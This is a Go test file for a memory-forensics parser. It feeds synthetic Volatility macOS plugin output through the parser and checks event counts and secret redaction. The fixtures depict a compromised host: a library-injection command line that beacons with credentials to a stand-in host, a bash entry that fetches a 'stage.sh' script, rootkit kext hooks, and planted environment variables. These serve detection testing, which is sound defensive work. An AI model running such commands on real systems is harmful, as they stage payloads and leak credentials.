package volatility

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/memory"
	"tracefall/internal/model"
)

func TestParseMacAnalysisAllMappersAndRedaction(t *testing.T) {
	collectedAt := time.Date(2026, 4, 2, 12, 0, 0, 0, time.UTC)
	a := memory.Analysis{
		Schema:      memory.AnalysisSchema,
		Volatility:  "2.28.2",
		Isolation:   "bubblewrap",
		ImageName:   "synthetic-macos-workstation.mem",
		ImageSize:   8 * 1024 * 1024,
		CollectedAt: collectedAt,
		Info: map[string]string{
			"OS":           "macos",
			"DarwinBanner": "Darwin Kernel Version 23.4.0: Synthetic XNU",
		},
		Plugins: []memory.PluginResult{
			{
				Logical: "mac_pslist",
				Plugin:  "mac.pslist.PsList",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"PID": float64(1), "PPID": float64(0), "Process": "launchd", "UID": float64(0), "Start Time": "2026-04-02T11:00:00+00:00"},
					{"PID": float64(512), "PPID": float64(1), "Process": "agent_sim", "UID": float64(501), "Start Time": "2026-04-02T11:30:00+00:00"},
				},
			},
			{
				Logical: "mac_pstree",
				Plugin:  "mac.pstree.PsTree",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{
						"PID": float64(1), "PPID": float64(0), "Process": "launchd",
						"__children": []any{
							map[string]any{"PID": float64(600), "PPID": float64(512), "Process": "helper_sim", "UID": float64(501)},
						},
					},
				},
			},
			{
				Logical: "mac_psaux",
				Plugin:  "mac.psaux.PsAux",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{
						"PID":     float64(512),
						"Process": "agent_sim",
						"ARGS":    "DYLD_INSERT_LIBRARIES=/tmp/inject_sim.dylib /usr/bin/curl https://alice:SyntheticCmdPass99@api.example.test/beacon --token=TokSynthetic88",
					},
				},
			},
			{
				Logical: "mac_netstat",
				Plugin:  "mac.netstat.Netstat",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Proto": "TCP", "Local IP": "192.0.2.25", "Local Port": float64(50123), "Remote IP": "198.51.100.42", "Remote Port": float64(443), "State": "ESTABLISHED", "Process": "agent_sim", "PID": float64(512)},
					{"Proto": "TCP", "Local IP": "0.0.0.0", "Local Port": float64(8443), "Remote IP": "0.0.0.0", "Remote Port": float64(0), "State": "LISTEN", "Process": "helper_sim", "PID": float64(600)},
					{"Proto": "UNIX", "Local IP": "/var/run/syslog", "Remote IP": ""},
				},
			},
			{
				Logical: "mac_ifconfig",
				Plugin:  "mac.ifconfig.Ifconfig",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Interface": "lo0", "IP Address": "127.0.0.1", "Promiscuous": "False"},
					{"Interface": "lo0", "IP Address": "::1", "Promiscuous": "False"},
					{"Interface": "en0", "IP Address": "192.0.2.25", "Promiscuous": "False"},
					{"Interface": "en1", "IP Address": "203.0.113.10", "Promiscuous": "True"},
				},
			},
			{
				Logical: "mac_bash",
				Plugin:  "mac.bash.Bash",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"PID": float64(512), "Process": "bash", "CommandTime": "2026-04-02T11:45:00+00:00", "Command": "curl -u bob:SyntheticBashSecret42 https://files.example.test/stage.sh"},
				},
			},
			{
				Logical: "mac_lsmod",
				Plugin:  "mac.lsmod.Lsmod",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Name": "com.apple.driver.AppleAPFS", "Offset": float64(0xffffff7f80100000), "Size": float64(65536)},
					{"Name": "org.example.stealthkext", "Offset": float64(0xffffff7f90200000), "Size": float64(32768)},
				},
			},
			{
				Logical: "mac_check_syscall",
				Plugin:  "mac.check_syscall.Check_syscall",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					// Benign — filtered out.
					{"Index": float64(1), "Handler Address": float64(0xffffff8000100000), "Module": "__kernel__", "Symbol": "_exit"},
					{"Index": float64(3), "Handler Address": float64(0xffffff8000100100), "Module": "mach_kernel", "Symbol": "_read"},
					// Anomalous — emitted.
					{"Index": float64(59), "Handler Address": float64(0xffffff7f90201000), "Module": "org.example.stealthkext", "Symbol": "hook_execve"},
					{"Index": float64(60), "Handler Address": float64(0xffffff7f90202000), "Module": "UNKNOWN", "Symbol": "UNKNOWN"},
				},
			},
			{
				Logical: "mac_check_trap_table",
				Plugin:  "mac.check_trap_table.Check_trap_table",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Index": float64(10), "Address": float64(0xffffff8000200000), "Module": "kernel", "Symbol": "mach_msg_trap"},
					{"Index": float64(45), "Address": float64(0xffffff7f90203000), "Module": "__kernel__", "Symbol": "HOOKED_task_for_pid"},
				},
			},
			{
				Logical: "mac_check_sysctl",
				Plugin:  "mac.check_sysctl.Check_sysctl",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Name": "kern.ostype", "Address": float64(0xffffff8000300000), "Module": "__kernel__", "Symbol": "_sysctl_handle_string"},
					{"Name": "kern.proc", "Address": float64(0xffffff7f90204000), "Module": "", "Symbol": "UNKNOWN"},
				},
			},
			{
				Logical: "mac_kauth_listeners",
				Plugin:  "mac.kauth_listeners.Kauth_listeners",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Name": "com.apple.kauth.vnode", "Module": "com.apple.security.sandbox", "Callback Address": float64(0xffffff7f80500000), "Symbol": "sb_vnode_cb"},
					{"Name": "stealth.kauth", "Module": "org.example.stealthkext", "Callback Address": float64(0xffffff7f90205000), "Symbol": "hide_vnode"},
				},
			},
			{
				Logical: "mac_socket_filters",
				Plugin:  "mac.socket_filters.Socket_filters",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Filter Name": "com.apple.nke.alf", "Module": "com.apple.nke.applicationfirewall", "Handler": float64(0xffffff7f80600000), "Symbol": "alf_cb"},
					{"Filter Name": "unbacked_flt", "Module": "UNKNOWN", "Handler": float64(0xffffff7f90206000), "Symbol": "UNKNOWN"},
				},
			},
			{
				Logical: "mac_timers",
				Plugin:  "mac.timers.Timers",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Module": "__kernel__", "Address": float64(0xffffff8000400000), "Function": "clock_deadline"},
					{"Module": "org.example.stealthkext", "Address": float64(0xffffff7f90207000), "Function": "beacon_timer_cb"},
				},
			},
			{
				Logical: "mac_malfind",
				Plugin:  "mac.malfind.Malfind",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{
						"PID":        float64(512),
						"Process":    "agent_sim",
						"Start":      float64(0x10a000000),
						"End":        float64(0x10a004000),
						"Protection": "rwx",
						"Hexdump":    "cf fa ed fe 07 00 00 01",
						"Disasm":     "nop; ret",
					},
				},
			},
			{
				Logical: "mac_lsof",
				Plugin:  "mac.lsof.Lsof",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					// Benign — filtered out.
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(1), "Path": "/usr/lib/libSystem.B.dylib"},
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(2), "Path": "/tmp/notes.txt"},
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(3), "Path": "/tmp/.DS_Store"},
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(4), "Path": "/var/log/system.log (deleted)"},
					// Anomalous — emitted.
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(5), "Path": "/usr/local/bin/ghost_agent (deleted)"},
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(6), "Path": "/tmp/.hidden_beacon"},
					{"PID": float64(512), "Process": "agent_sim", "FD": float64(7), "Path": "/Users/Shared/loader.dylib"},
				},
			},
			{
				Logical: "mac_envars",
				Plugin:  "mac.envars.Envars",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					// Benign — filtered out.
					{"PID": float64(512), "Process": "agent_sim", "Key": "PATH", "Value": "/usr/bin:/bin"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "HOME", "Value": "/Users/alice"},
					// Security-relevant — emitted.
					{"PID": float64(512), "Process": "agent_sim", "Key": "DYLD_LIBRARY_PATH", "Value": "/tmp/dylibs"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "HTTPS_PROXY", "Value": "http://proxyuser:SyntheticProxyPass77@proxy.example.test:8080"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "PYTHONSTARTUP", "Value": "/tmp/startup.py"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "NODE_OPTIONS", "Value": "--require /tmp/hook.js"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "AWS_SECRET_ACCESS_KEY", "Value": "SyntheticSecretKeyValue999"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "DB_PASSWORD", "Value": "SyntheticDBPassword888"},
					{"PID": float64(512), "Process": "agent_sim", "Key": "GITHUB_TOKEN", "Value": "SyntheticTokenValue777"},
				},
			},
		},
	}

	res, err := New().Parse(writeAnalysisJSON(t, a))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}

	byType := map[string][]model.Event{}
	for _, ev := range res.Events {
		byType[ev.EventType] = append(byType[ev.EventType], ev)
		if ev.Extra["memory_os"] != "macos" {
			t.Errorf("event %s missing memory_os=macos, got %q", ev.EventType, ev.Extra["memory_os"])
		}
	}

	// Processes: 2 from mac_pslist + 1 unique child from mac_pstree = 3.
	if got := len(byType[model.EventProcessCreate]); got != 3 {
		t.Errorf("processes: want 3, got %d", got)
	}
	// Network: 1 connection + 1 listener (UNIX skipped).
	if got := len(byType[model.EventNetworkConnection]); got != 1 {
		t.Errorf("network connections: want 1, got %d", got)
	}
	if got := len(byType[model.EventNetworkListener]); got != 1 {
		t.Errorf("network listeners: want 1, got %d", got)
	}
	// Bash console: 1.
	if got := len(byType[model.EventMemoryConsole]); got != 1 {
		t.Errorf("mac_bash: want 1, got %d", got)
	}
	// Kexts: 2.
	if got := len(byType[model.EventMemoryMacKernelExtension]); got != 2 {
		t.Errorf("mac_lsmod: want 2, got %d", got)
	}
	// Kernel hooks: 2 syscall + 1 trap + 1 sysctl = 4.
	if got := len(byType[model.EventMemoryMacKernelHook]); got != 4 {
		t.Errorf("mac kernel hooks: want 4, got %d", got)
	}
	// Filter hooks: 1 kauth + 1 socket_filter + 1 timer = 3.
	if got := len(byType[model.EventMemoryMacFilterHook]); got != 3 {
		t.Errorf("mac filter hooks: want 3, got %d", got)
	}
	// Malfind: 1.
	if got := len(byType[model.EventMemoryMacMalfind]); got != 1 {
		t.Errorf("mac_malfind: want 1, got %d", got)
	}
	// File handles: 3 (deleted_binary, hidden_dot_executable, temp_executable).
	if got := len(byType[model.EventMemoryMacFileHandle]); got != 3 {
		t.Errorf("mac_lsof: want 3, got %d", got)
	} else {
		anoms := map[string]int{}
		for _, ev := range byType[model.EventMemoryMacFileHandle] {
			anoms[ev.Extra["anomaly"]]++
		}
		if anoms["deleted_binary"] != 1 || anoms["hidden_dot_executable"] != 1 || anoms["temp_executable"] != 1 {
			t.Errorf("unexpected mac_lsof anomalies: %+v", anoms)
		}
	}
	// Envars: 7 from mac_envars + 1 DYLD_INSERT_LIBRARIES from mac_psaux = 8.
	if got := len(byType[model.EventMemoryMacEnvar]); got != 8 {
		t.Errorf("mac_envars (+psaux DYLD): want 8, got %d", got)
	} else {
		sawDyldPsaux := false
		for _, ev := range byType[model.EventMemoryMacEnvar] {
			if ev.Extra["env_key"] == "DYLD_INSERT_LIBRARIES" && ev.Extra["memory_source"] == "mac.psaux" {
				sawDyldPsaux = true
			}
			if isSecretEnvVarName(ev.Extra["env_key"]) && ev.Extra["env_value"] != "[REDACTED]" {
				t.Errorf("secret env %s was not redacted to [REDACTED]: %q", ev.Extra["env_key"], ev.Extra["env_value"])
			}
		}
		if !sawDyldPsaux {
			t.Errorf("expected DYLD_INSERT_LIBRARIES extracted from mac.psaux")
		}
	}

	// Snapshot summary & FOR518 mac_ifconfig host_ips.
	if got := len(byType[model.EventMemorySnapshot]); got != 1 {
		t.Fatalf("expected 1 memory_snapshot, got %d", got)
	}
	snap := byType[model.EventMemorySnapshot][0]
	if snap.Extra["host_ips"] != "en0:192.0.2.25, en1:203.0.113.10" {
		t.Errorf("unexpected snapshot host_ips: %q", snap.Extra["host_ips"])
	}
	if snap.Extra["timestamp_basis"] != "mac_latest_bash_time" {
		t.Errorf("unexpected snapshot timestamp_basis: %q", snap.Extra["timestamp_basis"])
	}
	if !strings.Contains(snap.Extra["darwin_banner"], "Darwin Kernel Version 23.4.0") {
		t.Errorf("unexpected darwin_banner: %q", snap.Extra["darwin_banner"])
	}

	// Verify NO synthetic secrets leaked into ANY event or RawEvidence.
	leaks := []string{
		"SyntheticCmdPass99",
		"TokSynthetic88",
		"SyntheticBashSecret42",
		"SyntheticProxyPass77",
		"SyntheticSecretKeyValue999",
		"SyntheticDBPassword888",
		"SyntheticTokenValue777",
	}
	for _, ev := range res.Events {
		for _, secret := range leaks {
			if strings.Contains(ev.CommandLine, secret) {
				t.Errorf("secret %q leaked into CommandLine of %s", secret, ev.EventType)
			}
			for k, v := range ev.Extra {
				if strings.Contains(v, secret) {
					t.Errorf("secret %q leaked into Extra[%s] of %s", secret, k, ev.EventType)
				}
			}
		}
	}
	for _, raw := range res.Raw {
		for _, secret := range leaks {
			if strings.Contains(raw.Raw, secret) {
				t.Errorf("secret %q leaked into RawEvidence (%s): %s", secret, raw.SourceReference, raw.Raw)
			}
		}
	}
}

func TestParseMacAnalysisFallbackCollectedAtTimestamp(t *testing.T) {
	collectedAt := time.Date(2026, 4, 5, 18, 30, 0, 0, time.UTC)
	a := memory.Analysis{
		Schema:      memory.AnalysisSchema,
		Volatility:  "2.28.2",
		ImageName:   "synthetic-mac-notime.mem",
		CollectedAt: collectedAt,
		Info: map[string]string{
			"OS": "darwin",
		},
		Plugins: []memory.PluginResult{
			{
				Logical: "mac_lsmod",
				Plugin:  "mac.lsmod.Lsmod",
				Status:  memory.StatusOK,
				Rows: []map[string]any{
					{"Name": "org.example.testkext", "Offset": float64(0xffffff7f90000000), "Size": float64(4096)},
				},
			},
		},
	}

	res, err := New().Parse(writeAnalysisJSON(t, a))
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("expected 2 events (kext + snapshot), got %d", len(res.Events))
	}
	for _, ev := range res.Events {
		if !ev.Timestamp.Equal(collectedAt) {
			t.Errorf("event %s timestamp=%v, want %v", ev.EventType, ev.Timestamp, collectedAt)
		}
		if ev.Extra["timestamp_basis"] != "memory_collected_at" {
			t.Errorf("event %s timestamp_basis=%q, want memory_collected_at", ev.EventType, ev.Extra["timestamp_basis"])
		}
	}
}
